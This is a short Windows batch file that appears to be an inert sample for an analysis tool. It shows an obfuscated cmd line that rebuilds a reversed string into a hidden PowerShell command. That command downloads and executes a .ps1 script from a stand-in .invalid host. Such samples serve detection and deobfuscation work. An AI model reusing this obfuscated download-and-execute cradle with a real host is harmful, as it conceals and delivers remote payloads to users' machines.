@echo off
rem Loupe example: inert, the host is on the reserved .invalid domain.
rem Invoke-DOSfuscation's reversed shape: the command, backwards, read a character
rem at a time with delayed expansion; the PowerShell it starts reorders its pieces.
^c^m%COMSPEC:~-5,1% /V:ON /C "set R=))'CbeW.teN tcejbO-weN(','nirtSdaolnwoD.)tneil','pmaxe.ndc//:sptth''(g',')''1sp.p/dilavni.el' f- '}0{}1{}2{}3{'(( xei c- neddih w- pon- llehsrewop&& f^or /L %%i in (145,-1,0) do set Q=!Q!!R:~%%i,1!&& if %%i==0 c^all %%Q:~3%%"
